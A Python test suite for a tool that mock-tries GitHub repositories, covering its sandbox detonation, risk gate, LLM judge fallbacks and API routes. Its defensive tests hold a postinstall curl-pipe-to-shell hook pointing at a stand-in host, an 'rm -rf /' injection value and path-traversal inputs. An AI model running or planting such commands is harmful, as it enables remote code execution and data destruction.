"""Step 8 tests: System-1 gate, brain fallbacks, trial pipeline, worker and FastAPI routes.

Nothing touches the network. OpenRouter/GitHub/Pinecone go through fake
``gateway_call`` functions, Ollama goes through an ``httpx.MockTransport``, and
the remote detonation chamber, Apify search and checkpoint restore are faked.
"""

from __future__ import annotations

import asyncio
import base64
import inspect
import json
import re
import threading
import time
from datetime import datetime, timedelta, timezone
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

from court import (
    archive,
    brain,
    checkpoints,
    detonate,
    docket,
    evidence,
    main,
    precedent,
    system1,
    telemetry,
    trial,
    worker,
)
from court.brain import CaseFile
from court.gateway import GatewayError
from court.telemetry import BudgetExceededError
from court.verdict import Defendant, DetonationReport, EgressAttempt, Evidence

CASE_ID = "GC-20261128-abc123"
ADMIN_TOKEN = "s3cret-test-token"
ALL_TRIAL_EVENTS = [
    "DOCKET_LOADED",
    "CHECKPOINT_CREATED",
    "DETONATING",
    "CHECKPOINT_RESTORED",
    "APIFY_EVIDENCE",
    "PINECONE_PRECEDENT",
    "SYSTEM1_GATE",
    "DELIBERATING",
    "VERDICT_STAMPED",
    "ARCHIVED",
    "DONE",
]


def run(coro):
    return asyncio.run(coro)


# --------------------------------------------------------------------------- #
# Fakes
# --------------------------------------------------------------------------- #
def _allowed_ids_from_prompt(messages: list[dict[str, str]]) -> list[str]:
    text = "\n".join(m["content"] for m in messages)
    match = re.findall(r"Allowed exhibit_refs: ([A-Z0-9, ]+)", text)
    return [x.strip() for x in match[-1].split(",")] if match else ["G1"]


def _judge_json(verdict: str, refs: list[str], confidence: float = 0.81) -> str:
    return json.dumps(
        {
            "verdict": verdict,
            "model_reported_confidence": confidence,
            "ruling": f"The court finds Exhibit {refs[0]} persuasive.",
            "charges": [
                {
                    "id": "ABANDONMENT",
                    "title": "Abandonment of a repository",
                    "description": "Left to go cold.",
                    "severity": "felony",
                    "exhibit_refs": refs,
                }
            ],
        }
    )


class FakeOpenRouter:
    """Stands in for ``gateway_call`` inside ``court.brain``."""

    def __init__(self, mode: str = "ok", judge_verdict: str = "ROAST", judge_replies: list[str] | None = None,
                 text: str | None = None):
        self.mode = mode
        self.judge_verdict = judge_verdict
        self.judge_replies = list(judge_replies or [])
        self.text = text
        self.calls: list[dict[str, Any]] = []

    async def __call__(self, connector: str, path: str, method: str = "GET", **kwargs: Any) -> Any:
        self.calls.append({"connector": connector, "path": path, "method": method, **kwargs})
        assert connector == "openrouter" and path == "v1/chat/completions" and method == "POST"
        assert kwargs["json"]["model"] == "openrouter/free"
        assert kwargs["budget_bucket"] == "openrouter"
        if self.mode == "rate_limited":
            raise GatewayError("openrouter", path, 429, "rate limited")
        if self.mode == "budget":
            raise BudgetExceededError("openrouter", 45, 45)
        messages = kwargs["json"]["messages"]
        if messages[0]["content"].startswith("You are the Presiding Judge"):
            if self.judge_replies:
                content = self.judge_replies.pop(0)
            else:
                content = _judge_json(self.judge_verdict, _allowed_ids_from_prompt(messages)[:1])
        else:
            content = self.text or "The record speaks plainly (Exhibit G1). Pass the cranberry sauce. Twice."
        return {"model": "fake/free-model", "choices": [{"message": {"content": content}}]}


class FakeOllama:
    """``httpx.MockTransport`` handler for ``/api/tags`` and ``/api/chat``."""

    def __init__(self, up: bool = True, judge_verdict: str = "PARDON"):
        self.up = up
        self.judge_verdict = judge_verdict
        self.chat_bodies: list[dict[str, Any]] = []

    def __call__(self, request: httpx.Request) -> httpx.Response:
        if not self.up:
            raise httpx.ConnectError("connection refused", request=request)
        if request.url.path == "/api/tags":
            return httpx.Response(200, json={"models": [{"name": "gemma3:1b"}]})
        body = json.loads(request.content)
        self.chat_bodies.append(body)
        schema = body.get("format")
        if isinstance(schema, dict) and "verdict" in schema["properties"]:
            ids = schema["properties"]["charges"]["items"]["properties"]["exhibit_refs"]["items"]["enum"]
            content = _judge_json(self.judge_verdict, ids[:1], 0.66)
        elif isinstance(schema, dict) and "tags" in schema["properties"]:
            ids = schema["properties"]["tags"]["items"]["properties"]["exhibit_refs"]["items"]["enum"]
            content = json.dumps(
                {"tags": [{"charge": "ABANDONMENT", "severity": "felony", "exhibit_refs": [ids[0], "Z9"]}], "tone": "stern"}
            )
        else:
            content = "Exhibit G1 tells the whole story. The gravy is cold and so is this repo."
        return httpx.Response(200, json={"message": {"role": "assistant", "content": content}})


def _repo_json(full_name: str, days_idle: int) -> dict[str, Any]:
    owner, name = full_name.split("/")
    pushed = datetime.now(timezone.utc) - timedelta(days=days_idle)
    return {
        "full_name": full_name,
        "name": name,
        "owner": {"login": owner, "html_url": f"https://github.com/{owner}"},
        "html_url": f"https://github.com/{full_name}",
        "pushed_at": pushed.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "stargazers_count": 4,
        "language": "JavaScript",
        "description": "Pads strings on the left",
        "fork": False,
    }


class FakeGitHub:
    def __init__(self, days_idle: int = 900):
        self.days_idle = days_idle
        self.calls: list[dict[str, Any]] = []

    async def __call__(self, connector: str, path: str, method: str = "GET", **kwargs: Any) -> Any:
        self.calls.append({"connector": connector, "path": path, "method": method.upper(), **kwargs})
        assert connector == "github"
        if method.upper() == "PATCH":
            return {"full_name": path.split("/", 1)[1], "archived": bool(kwargs.get("json", {}).get("archived"))}
        if path.endswith("/readme"):
            return {"encoding": "base64", "content": base64.b64encode(b"# left-pad\nPads strings. TODO: tests").decode()}
        m = re.match(r"^repos/([^/]+/[^/]+)$", path)
        if m:
            return _repo_json(m.group(1), self.days_idle)
        m = re.match(r"^users/([^/?]+)/repos", path)
        if m:
            return [_repo_json(f"{m.group(1)}/old-thing", 1200), _repo_json(f"{m.group(1)}/older-thing", 1500)]
        raise GatewayError(connector, path, 404, "no fake route")


async def _pinecone_down(connector: str, path: str, method: str = "GET", **kwargs: Any) -> Any:
    raise GatewayError(connector, path, 503, "pinecone unavailable in tests")


def _report(**overrides: Any) -> DetonationReport:
    base: dict[str, Any] = dict(
        command="detonate https://github.com/octocat/left-pad",
        exit_code=0,
        duration_ms=1500.0,
        ecosystem="node",
        checkpoint_id="v7",
        checkpoint_restored=True,
        trace_mode="strace",
        lifecycle_scripts=["package.json:postinstall: node build.js"],
        todo_shame_count=12,
    )
    base.update(overrides)
    return DetonationReport(**base)


class FakeChamber:
    def __init__(self, report: DetonationReport | None = None):
        self.report = report or _report()
        self.calls: list[dict[str, Any]] = []
        self.restores: list[str] = []

    async def detonate(self, repo_url: str, case_id: str, on_event=None, skip_dynamic: bool = False) -> DetonationReport:
        self.calls.append({"repo_url": repo_url, "case_id": case_id, "skip_dynamic": skip_dynamic})
        for event in (
            {"step": "checkpoint_created", "checkpoint_id": self.report.checkpoint_id, "case_id": case_id},
            {"step": "cloning", "repo_url": repo_url},
            {"step": "restoring", "checkpoint_id": self.report.checkpoint_id},
            {"step": "restored", "restored": True, "detail": "ok"},
        ):
            result = on_event(event) if on_event else None
            if inspect.isawaitable(result):
                await result
        return self.report.model_copy(update={"case_id": case_id, "repo_url": repo_url})

    async def restore(self, checkpoint_id: str) -> dict[str, Any]:
        self.restores.append(checkpoint_id)
        return {"restored": True, "checkpoint_id": checkpoint_id, "status": "running", "detail": "ok"}


async def _fake_web(defendant: Defendant, lifecycle_scripts: list[str]) -> list[Evidence]:
    return [
        Evidence(
            id="W1",
            source="apify",
            title=f"{defendant.repo} CVE-2099-12345 advisory",
            excerpt="Prototype pollution in an old release.",
            url="https://example.org/advisory/CVE-2099-12345",
        )
    ]


# --------------------------------------------------------------------------- #
# Fixtures
# --------------------------------------------------------------------------- #
@pytest.fixture(autouse=True)
def _isolated(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    telemetry.set_db_path(tmp_path / "hud.db")
    monkeypatch.setattr(archive, "ARCHIVE_DIR", tmp_path / "archive")
    monkeypatch.setattr(archive, "DOCKET_FILE", tmp_path / "docket.txt")
    monkeypatch.setattr(trial, "CASES_DIR", tmp_path / "cases")
    monkeypatch.setattr(main, "WEB_DIR", tmp_path / "web")
    monkeypatch.delenv("GOBBLE_ADMIN_TOKEN", raising=False)
    monkeypatch.delenv("TYPESAFE_API_KEY", raising=False)
    monkeypatch.delenv("GOBBLE_OLLAMA_URL", raising=False)
    monkeypatch.delenv("GOBBLE_OLLAMA_MODEL", raising=False)
    trial.store.reset()
    precedent.reset_index_cache()
    system1.set_typesafe_adapter(None)
    yield
    trial.store.reset()
    precedent.reset_index_cache()


@pytest.fixture
def ollama(monkeypatch) -> FakeOllama:
    fake = FakeOllama()
    monkeypatch.setattr(brain, "OLLAMA_TRANSPORT", httpx.MockTransport(fake))
    return fake


@pytest.fixture
def openrouter(monkeypatch) -> FakeOpenRouter:
    fake = FakeOpenRouter()
    monkeypatch.setattr(brain, "gateway_call", fake)
    return fake


@pytest.fixture
def court(monkeypatch, ollama, openrouter) -> dict[str, Any]:
    """Every external dependency of a full trial, faked."""
    github = FakeGitHub()
    chamber = FakeChamber()
    monkeypatch.setattr(docket, "gateway_call", github)
    monkeypatch.setattr(main, "gateway_call", github)
    monkeypatch.setattr(precedent, "gateway_call", _pinecone_down)
    monkeypatch.setattr(detonate, "detonate_repo", chamber.detonate)
    monkeypatch.setattr(checkpoints, "restore_checkpoint", chamber.restore)
    monkeypatch.setattr(evidence, "gather_web_evidence", _fake_web)
    return {"github": github, "chamber": chamber, "ollama": ollama, "openrouter": openrouter}


@pytest.fixture
def client(court):
    with TestClient(main.app) as c:
        yield c


def wait_for(client: TestClient, case_id: str, *, timeout: float = 15.0, statuses=("done", "error")) -> dict[str, Any]:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        body = client.get(f"/api/cases/{case_id}").json()
        if body.get("status") in statuses and worker.get_worker().current is None:
            return body
        time.sleep(0.02)
    raise AssertionError(f"case {case_id} did not finish: {body.get('status')}")


def make_case(
    *,
    days_idle: int | None = 900,
    scripts: tuple[str, ...] = (),
    egress: tuple[EgressAttempt, ...] = (),
    todo: int = 0,
    web: tuple[Evidence, ...] = (),
    repo: str = "left-pad",
    rebuttal: str | None = None,
) -> CaseFile:
    defendant = Defendant(
        github_login="octocat",
        repo=repo,
        full_name=f"octocat/{repo}",
        html_url=f"https://github.com/octocat/{repo}",
        days_idle=days_idle,
        stars=3,
        mugshot_seed="abcdef0123456789",
    )
    report = _report(lifecycle_scripts=list(scripts), egress_attempts=list(egress), todo_shame_count=todo)
    exhibits, kinds = trial.build_base_exhibits(defendant, "# left-pad\nPads strings.")
    det, det_kinds = trial.build_detonation_exhibits(report, defendant.html_url)
    exhibits += det
    kinds.update(det_kinds)
    for w in web:
        exhibits.append(w)
        kinds[w.id] = "web"
    signals = system1.compute_signals(defendant, report, exhibits)
    return CaseFile(
        case_id=CASE_ID,
        defendant=defendant,
        evidence=exhibits,
        exhibit_kinds=kinds,
        detonation=report,
        gate=system1.gate_from_signals(signals),
        signals=signals,
        rebuttal=rebuttal,
    )


# --------------------------------------------------------------------------- #
# System-1
# --------------------------------------------------------------------------- #
def _gate(days_idle=None, report=None, web=(), repo="left-pad"):
    defendant = Defendant(github_login="octocat", repo=repo, full_name=f"octocat/{repo}", days_idle=days_idle)
    return system1.evaluate_system1(defendant, report, list(web))


def test_system1_auto_clear_for_active_clean_repo():
    gate = _gate(days_idle=20, report=_report(lifecycle_scripts=[], todo_shame_count=3))
    assert gate.route == "AUTO_CLEAR"
    assert gate.passed is True
    assert gate.risk_score < 0.25
    assert gate.model == "system1-deterministic"


def test_system1_idle_weight_escalates_abandoned_repos_only():
    assert system1.WEIGHTS["days_idle_norm"] == 0.35
    one_year = _gate(days_idle=365, report=_report(lifecycle_scripts=[], todo_shame_count=0))
    assert one_year.route == "AUTO_CLEAR"
    abandoned = _gate(days_idle=600, report=_report(lifecycle_scripts=[], todo_shame_count=0))
    assert abandoned.route == "ESCALATE"
    assert abandoned.passed is False
    assert 0.25 <= abandoned.risk_score <= 0.72


def test_system1_hard_stop_for_curl_postinstall_with_live_egress():
    report = _report(
        lifecycle_scripts=["package.json:postinstall: curl -s http://x.example/p.sh | sh"],
        egress_attempts=[EgressAttempt(ip="203.0.113.9", port=443, result="0")],
    )
    gate = _gate(days_idle=10, report=report)
    assert gate.route == "HARD_STOP"
    assert gate.passed is False
    assert gate.risk_score > 0.72
    assert any("egress_risk" in r for r in gate.reasons)


def test_system1_signals_cve_and_typosquat():
    web = [Evidence(id="W1", source="apify", title="CVE-2099-0001 in thing", url="https://e.org")]
    signals = system1.compute_signals(Defendant(github_login="x", repo="reqeusts"), None, web)
    assert signals["cve_evidence_risk"] >= 0.7
    assert signals["typosquat_risk"] == 1.0
    assert system1.typosquat_match("requests")[0] == 0.0
    assert system1.typosquat_match("l0dash") == (1.0, "lodash")


def test_system1_breakdown_and_honest_engine(monkeypatch):
    monkeypatch.setenv("TYPESAFE_API_KEY", "present-but-unused")
    bd = system1.signal_breakdown(Defendant(github_login="x", repo="y", days_idle=730), _report(), [])
    assert set(bd["signals"]) == set(system1.SIGNAL_NAMES)
    assert bd["signals"]["days_idle_norm"] == {"value": 1.0, "weight": 0.35, "contribution": 0.35}
    assert bd["engine"] == "deterministic_local"
    assert bd["cost_usd"] == 0.0
    assert bd["typesafe_key_present"] is True
    assert bd["remote_adapter"] == "not_configured"
    assert bd["route"] in ("AUTO_CLEAR", "ESCALATE", "HARD_STOP")


# --------------------------------------------------------------------------- #
# Brain
# --------------------------------------------------------------------------- #
def test_brain_falls_back_to_grounded_templates_when_both_llms_fail(monkeypatch):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(mode="rate_limited"))
    monkeypatch.setattr(brain, "OLLAMA_TRANSPORT", httpx.MockTransport(FakeOllama(up=False)))
    case = make_case(scripts=("package.json:postinstall: node build.js",), todo=15)

    rubric = run(brain.tag_rubric(case))
    pros = run(brain.prosecute(case, rubric))
    ruling = run(brain.judge(case, pros.text, "defense", rubric))

    assert rubric["engine"] == "deterministic"
    assert pros.engine == "template"
    assert ruling.engine == "template"
    assert ruling.schema_valid is False
    assert ruling.verdict in ("PARDON", "ROAST")
    known = set(case.exhibit_ids)
    assert ruling.charges and all(set(c.exhibit_refs) <= known for c in ruling.charges)
    assert not brain.citation_problem(pros.text, case)


def test_brain_openrouter_over_budget_uses_ollama_with_json_schema(monkeypatch, ollama):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(mode="budget"))
    case = make_case()
    ruling = run(brain.judge(case, "p", "d", {"tags": [], "engine": "x"}))
    assert ruling.engine == "ollama:gemma3:1b"
    assert ruling.schema_valid is True
    judge_body = ollama.chat_bodies[-1]
    enum = judge_body["format"]["properties"]["charges"]["items"]["properties"]["exhibit_refs"]["items"]["enum"]
    assert enum == case.exhibit_ids
    assert judge_body["stream"] is False


def test_ollama_judge_uses_constrained_schema_and_larger_budget(monkeypatch, ollama):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(mode="budget"))
    case = make_case()
    ruling = run(brain.judge(case, "p", "d", {"tags": [], "engine": "x"}))
    assert ruling.schema_valid is True
    body = ollama.chat_bodies[-1]
    fmt = body["format"]
    assert set(fmt["required"]) >= {"verdict", "model_reported_confidence", "charges"}
    assert fmt["properties"]["verdict"]["enum"] == ["PARDON", "ROAST"]
    charges = fmt["properties"]["charges"]
    assert charges["minItems"] == 1 and charges["maxItems"] == 3
    item = charges["items"]["properties"]
    assert item["id"]["enum"] == list(brain.CHARGE_IDS)
    assert {"title", "severity", "summary", "exhibit_refs"} <= set(item)
    assert item["exhibit_refs"]["items"]["enum"] == case.exhibit_ids
    assert body["options"]["num_predict"] >= 400


def test_rubric_drops_exhibits_that_do_not_exist(ollama):
    case = make_case()
    rubric = run(brain.tag_rubric(case))
    assert rubric["engine"] == "ollama:gemma3:1b"
    assert rubric["tags"][0]["exhibit_refs"] == ["G1"]  # "Z9" was discarded


def test_judge_retries_once_on_fake_exhibit_then_validates(monkeypatch, ollama):
    fake = FakeOpenRouter(judge_replies=[_judge_json("ROAST", ["W99"]), _judge_json("ROAST", ["G1"])])
    monkeypatch.setattr(brain, "gateway_call", fake)
    ruling = run(brain.judge(make_case(), "p", "d", {"tags": []}))
    assert ruling.schema_valid is True
    assert ruling.attempts == 2
    assert "W99" in ruling.errors[0]
    assert ruling.charges[0].exhibit_refs == ["G1"]


def _drifted_judge_json(ref: str) -> str:
    data = json.loads(_judge_json("ROASTED", [ref]))
    data["confidence"] = data.pop("model_reported_confidence")
    data["ruling"] = "The court finds Exhibit G1 persuasive."
    return json.dumps(data)


def test_judge_normalizes_free_model_formatting_drift(monkeypatch, ollama):
    fake = FakeOpenRouter(judge_replies=[_drifted_judge_json("Exhibit G1")])
    monkeypatch.setattr(brain, "gateway_call", fake)
    ruling = run(brain.judge(make_case(), "p", "d", {"tags": []}))
    assert ruling.schema_valid is True
    assert ruling.attempts == 1
    assert ruling.verdict == "ROAST"
    assert ruling.confidence == 0.81
    assert ruling.charges[0].exhibit_refs == ["G1"]


def test_judge_normalizer_still_rejects_fabricated_exhibit(monkeypatch, ollama):
    fake = FakeOpenRouter(judge_replies=[_drifted_judge_json("(Exhibit W99)"), _drifted_judge_json("(Exhibit W99)")])
    monkeypatch.setattr(brain, "gateway_call", fake)
    ruling = run(brain.judge(make_case(), "p", "d", {"tags": []}))
    assert ruling.schema_valid is False
    assert ruling.engine == "template"
    assert all("W99" in e for e in ruling.errors)


def test_judge_invalid_twice_uses_template_and_marks_schema_invalid(monkeypatch, ollama):
    fake = FakeOpenRouter(judge_replies=["not json at all", _judge_json("ROAST", ["D99"])])
    monkeypatch.setattr(brain, "gateway_call", fake)
    ruling = run(brain.judge(make_case(), "p", "d", {"tags": []}))
    assert ruling.schema_valid is False
    assert ruling.engine == "template"
    assert len(ruling.errors) == 2


def test_hard_stop_fixes_verdict_to_roast(monkeypatch, ollama):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(judge_verdict="PARDON"))
    case = make_case(
        scripts=("package.json:postinstall: curl http://x | sh",),
        egress=(EgressAttempt(ip="198.51.100.4", port=80, result="0"),),
    )
    assert case.route == "HARD_STOP"
    ruling = run(brain.judge(case, "p", "d", {"tags": []}))
    assert ruling.verdict == "ROAST"
    assert ruling.overridden is True


def test_auto_clear_never_spends_openrouter_budget(openrouter, ollama):
    case = make_case(days_idle=10)
    assert case.route == "AUTO_CLEAR"
    run(brain.prosecute(case, {"tags": []}))
    ruling = run(brain.judge(case, "p", "d", {"tags": []}))
    assert openrouter.calls == []
    assert ruling.engine.startswith("ollama:")


def test_brief_citing_unknown_exhibit_is_rejected(monkeypatch, ollama):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(text="As Exhibit D42 proves, guilty."))
    result = run(brain.prosecute(make_case(), {"tags": []}))
    assert result.engine == "ollama:gemma3:1b"
    assert "D42" not in result.text


# --------------------------------------------------------------------------- #
# Full pipeline + persistence (via the API and the worker)
# --------------------------------------------------------------------------- #
def test_full_trial_pipeline_persists_and_records_hud(client, court, tmp_path):
    resp = client.post("/api/docket", json={"repo_url": "https://github.com/octocat/left-pad"})
    assert resp.status_code == 202
    case_id = resp.json()["case_ids"][0]
    case = wait_for(client, case_id)

    assert case["status"] == "done", case.get("error")
    types = [e["type"] for e in case["events"]]
    for required in ALL_TRIAL_EVENTS:
        assert required in types, required
    assert types[-1] == "DONE"
    assert [e["seq"] for e in case["events"]] == list(range(1, len(types) + 1))

    ids = [e["id"] for e in case["evidence"]]
    assert ids[:2] == ["G1", "G2"] and "D1" in ids and "W1" in ids
    verdict = case["verdict"]
    assert verdict["verdict"] in ("PARDON", "ROAST")
    for charge in verdict["charges"]:
        assert set(charge["exhibit_refs"]) <= set(ids)
    assert case["system1"]["gate"]["route"] == "ESCALATE"
    assert set(case["system1"]["breakdown"]["signals"]) == set(system1.SIGNAL_NAMES)
    assert case["version"] == 1
    assert court["chamber"].calls[0]["repo_url"] == "https://github.com/octocat/left-pad"
    assert court["openrouter"].calls, "ESCALATE cases deliberate on OpenRouter"
    assert re.search(r"Exhibit [GDW]\d+", verdict["uncle_remark"])

    md = tmp_path / "archive" / "DOSSIER_octocat__left-pad_v1.md"
    pdf = tmp_path / "archive" / "DECREE_octocat__left-pad_v1.pdf"
    assert md.is_file() and pdf.is_file()
    assert case["archive"]["md_url"] == "/archive/DOSSIER_octocat__left-pad_v1.md"

    hud = telemetry.get_hud_snapshot()
    assert hud["cases_total"] == 1
    assert hud["schema_valid_pct"] == 100.0

    # Survives a restart: drop the in-memory cache and reload from data/cases/.
    assert (tmp_path / "cases" / f"{case_id}.json").is_file()
    trial.store.reset()
    reloaded = trial.store.get(case_id)
    assert reloaded["verdict"]["verdict"] == verdict["verdict"]
    assert len(reloaded["events"]) == len(case["events"])


def test_trial_survives_every_llm_being_down(monkeypatch, client, court):
    monkeypatch.setattr(brain, "gateway_call", FakeOpenRouter(mode="rate_limited"))
    monkeypatch.setattr(brain, "OLLAMA_TRANSPORT", httpx.MockTransport(FakeOllama(up=False)))
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    case = wait_for(client, case_id)
    assert case["status"] == "done"
    assert case["versions"][0]["engines"]["judge"] == "template"
    assert case["versions"][0]["schema_valid"] is False
    assert telemetry.get_hud_snapshot()["schema_valid_pct"] == 0.0


def test_sse_stream_replays_history_and_honours_last_event_id(client):
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    case = wait_for(client, case_id)
    with client.stream("GET", f"/api/cases/{case_id}/stream") as resp:
        assert resp.headers["content-type"].startswith("text/event-stream")
        events = [json.loads(line[6:]) for line in resp.iter_lines() if line.startswith("data: ")]
    assert [e["type"] for e in events] == [e["type"] for e in case["events"]]

    with client.stream("GET", f"/api/cases/{case_id}/stream", headers={"Last-Event-ID": "3"}) as resp:
        seqs = [json.loads(line[6:])["seq"] for line in resp.iter_lines() if line.startswith("data: ")]
    assert seqs[0] == 4


def test_sse_late_subscriber_gets_history_then_live_events(client, court, monkeypatch):
    release = threading.Event()
    chamber: FakeChamber = court["chamber"]
    real_detonate = chamber.detonate

    async def slow_detonate(*args: Any, **kwargs: Any) -> DetonationReport:
        await asyncio.get_running_loop().run_in_executor(None, release.wait, 10)
        return await real_detonate(*args, **kwargs)

    monkeypatch.setattr(detonate, "detonate_repo", slow_detonate)
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    deadline = time.monotonic() + 5
    while not any(e["type"] == "DOCKET_LOADED" for e in client.get(f"/api/cases/{case_id}").json()["events"]):
        assert time.monotonic() < deadline
        time.sleep(0.02)

    timer = threading.Timer(0.3, release.set)
    timer.start()
    try:
        with client.stream("GET", f"/api/cases/{case_id}/stream") as resp:
            events = [json.loads(line[6:]) for line in resp.iter_lines() if line.startswith("data: ")]
    finally:
        timer.cancel()
        release.set()

    types = [e["type"] for e in events]
    assert types[0] == "DOCKET_LOADED"  # replayed from history
    assert types[-1] == "DONE"  # delivered live, then the stream closed
    assert [e["seq"] for e in events] == list(range(1, len(events) + 1))  # no gaps, no duplicates
    assert "VERDICT_STAMPED" in types


# --------------------------------------------------------------------------- #
# API routes
# --------------------------------------------------------------------------- #
def test_health_reports_live_ollama(client, court):
    body = client.get("/health").json()
    assert body == {
        "status": "ok",
        "ollama_ok": True,
        "ollama_model": "gemma3:1b",
        "ollama_model_available": True,
        "total_cost_usd": 0.0,
    }
    court["ollama"].up = False
    body = client.get("/health").json()
    assert body["status"] == "ok" and body["ollama_ok"] is False


def test_root_serves_placeholder_then_web_index(client, tmp_path):
    resp = client.get("/")
    assert resp.status_code == 200 and "Gobble Court" in resp.text
    assert client.get("/web/app.js").status_code == 404
    (tmp_path / "web").mkdir()
    (tmp_path / "web" / "index.html").write_text("<h1>courtroom</h1>")
    assert client.get("/").text == "<h1>courtroom</h1>"


def test_docket_validation_and_username_queue(client, court):
    assert client.post("/api/docket", json={}).status_code == 422
    both = {"repo_url": "octocat/left-pad", "github_username": "octocat"}
    assert client.post("/api/docket", json=both).status_code == 422
    assert client.post("/api/docket", json={"github_username": "octocat", "limit": 11}).status_code == 422
    assert client.post("/api/docket", json={"repo_url": "not a repo; rm -rf /"}).status_code == 400

    resp = client.post("/api/docket", json={"github_username": "octocat", "limit": 2, "skip_dynamic": True})
    assert resp.status_code == 202
    body = resp.json()
    assert body["queued"] == 2
    for case_id in body["case_ids"]:
        wait_for(client, case_id)
    assert all(c["skip_dynamic"] for c in court["chamber"].calls)

    listing = client.get("/api/cases").json()["cases"]
    assert [c["case_id"] for c in listing] == sorted(body["case_ids"], key=lambda i: next(
        c["created_at"] for c in listing if c["case_id"] == i), reverse=True)
    assert client.get("/api/cases/GC-20990101-ffffff").status_code == 404


def test_docket_poll_skips_existing_and_invalid(client, tmp_path):
    first = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    wait_for(client, first)
    (tmp_path / "docket.txt").write_text(
        "octocat/left-pad  # already tried\nhttps://github.com/octocat/new-thing\noctocat/new-thing\nnot/a/valid repo\n"
    )
    body = client.post("/api/docket/poll").json()
    assert [q["repo"] for q in body["queued"]] == ["octocat/new-thing"]
    assert body["skipped"] == ["octocat/left-pad", "octocat/new-thing"]
    assert body["invalid"] == ["not/a/valid repo"]
    wait_for(client, body["case_ids"][0])


def test_mugshot_svg(client):
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    wait_for(client, case_id)
    resp = client.get(f"/api/cases/{case_id}/mugshot.svg")
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("image/svg+xml")
    assert resp.text.lstrip().startswith("<svg") and case_id in resp.text


def test_archive_serving_and_path_traversal(client, tmp_path):
    arch = tmp_path / "archive"
    arch.mkdir(exist_ok=True)
    (arch / "DOSSIER_x_v1.md").write_text("# dossier")
    (arch / "DECREE_x_v1.pdf").write_bytes(b"%PDF-1.4 fake")
    (tmp_path / "secret.md").write_text("top secret")
    (arch / "link.md").symlink_to(tmp_path / "secret.md")

    md = client.get("/archive/DOSSIER_x_v1.md")
    assert md.status_code == 200 and md.headers["content-type"].startswith("text/markdown")
    pdf = client.get("/archive/DECREE_x_v1.pdf")
    assert pdf.status_code == 200 and pdf.headers["content-type"] == "application/pdf"

    for bad in ("..%2Fsecret.md", "%2E%2E%2Fsecret.md", "..secret.md", ".hidden.md", "hud.db", "notes.txt", "link.md"):
        resp = client.get(f"/archive/{bad}")
        assert resp.status_code in (400, 404), bad
        assert "top secret" not in resp.text
    assert client.get("/archive/../secret.md").status_code == 404
    assert client.get("/archive/missing_v1.pdf").status_code == 404


def test_appeal_bumps_version_restores_checkpoint_and_rearchives(client, court, tmp_path):
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    wait_for(client, case_id)

    assert client.post(f"/api/appeal/{case_id}", json={"rebuttal": "   "}).status_code == 422
    resp = client.post(f"/api/appeal/{case_id}", json={"rebuttal": "It is finished software, not abandoned."})
    assert resp.status_code == 202
    assert resp.json()["version"] == 2 and resp.json()["previous_version"] == 1
    case = wait_for(client, case_id)

    assert case["status"] == "done"
    assert court["chamber"].restores == ["v7"]
    assert case["version"] == 2 and case["verdict"]["version"] == 2
    assert [v["version"] for v in case["versions"]] == [1, 2]
    assert case["versions"][1]["rebuttal"] == "It is finished software, not abandoned."
    assert (tmp_path / "archive" / "DECREE_octocat__left-pad_v2.pdf").is_file()
    assert (tmp_path / "archive" / "DOSSIER_octocat__left-pad_v2.md").is_file()
    appeal_events = [e for e in case["events"] if e["job"] == "appeal-v2"]
    assert appeal_events[0]["type"] == "CHECKPOINT_RESTORED" and appeal_events[0]["data"]["restored"] is True
    assert appeal_events[-1]["type"] == "DONE"
    defense_prompts = [c["json"]["messages"][1]["content"] for c in court["openrouter"].calls
                       if c["json"]["messages"][0]["content"].startswith("You are the Defense")]
    assert "<<<REBUTTAL" in defense_prompts[-1]

    conn = telemetry._connect()
    try:
        row = conn.execute("SELECT version FROM cases WHERE case_id = ?", (case_id,)).fetchone()
    finally:
        conn.close()
    assert row["version"] == 2


def test_appeal_rejected_without_verdict_or_case(client):
    record = trial.store.create(trial.new_case_record("octocat/left-pad", case_id="GC-20261128-000001"))
    record["status"] = "error"
    assert client.post("/api/appeal/GC-20261128-000001", json={"rebuttal": "please"}).status_code == 409
    assert client.post("/api/appeal/GC-20990101-ffffff", json={"rebuttal": "please"}).status_code == 404


def test_archive_github_is_fail_closed_and_never_deletes(client, court, monkeypatch):
    case_id = client.post("/api/docket", json={"repo_url": "octocat/left-pad"}).json()["case_ids"][0]
    wait_for(client, case_id)
    url = f"/api/archive-github/{case_id}"

    # No GOBBLE_ADMIN_TOKEN configured: always 403, even with a header.
    assert client.post(url, json={"confirm": True}).status_code == 403
    assert client.post(url, json={"confirm": True}, headers={"X-Gobble-Admin": "anything"}).status_code == 403

    monkeypatch.setenv("GOBBLE_ADMIN_TOKEN", ADMIN_TOKEN)
    assert client.post(url, json={"confirm": True}, headers={"X-Gobble-Admin": "wrong"}).status_code == 403
    good = {"X-Gobble-Admin": ADMIN_TOKEN}
    assert client.post(url, json={}, headers=good).status_code == 400
    assert client.post(url, json={"confirm": "true"}, headers=good).status_code == 400
    assert client.post(url, content=b"not json", headers=good).status_code == 400
    assert not [c for c in court["github"].calls if c["method"] == "PATCH"]

    resp = client.post(url, json={"confirm": True}, headers=good)
    assert resp.status_code == 200
    assert resp.json() == {"case_id": case_id, "repo": "octocat/left-pad", "archived": True}
    patches = [c for c in court["github"].calls if c["method"] == "PATCH"]
    assert patches == [{"connector": "github", "path": "repos/octocat/left-pad", "method": "PATCH",
                        "json": {"archived": True}}]
    assert not [c for c in court["github"].calls if c["method"] == "DELETE"]
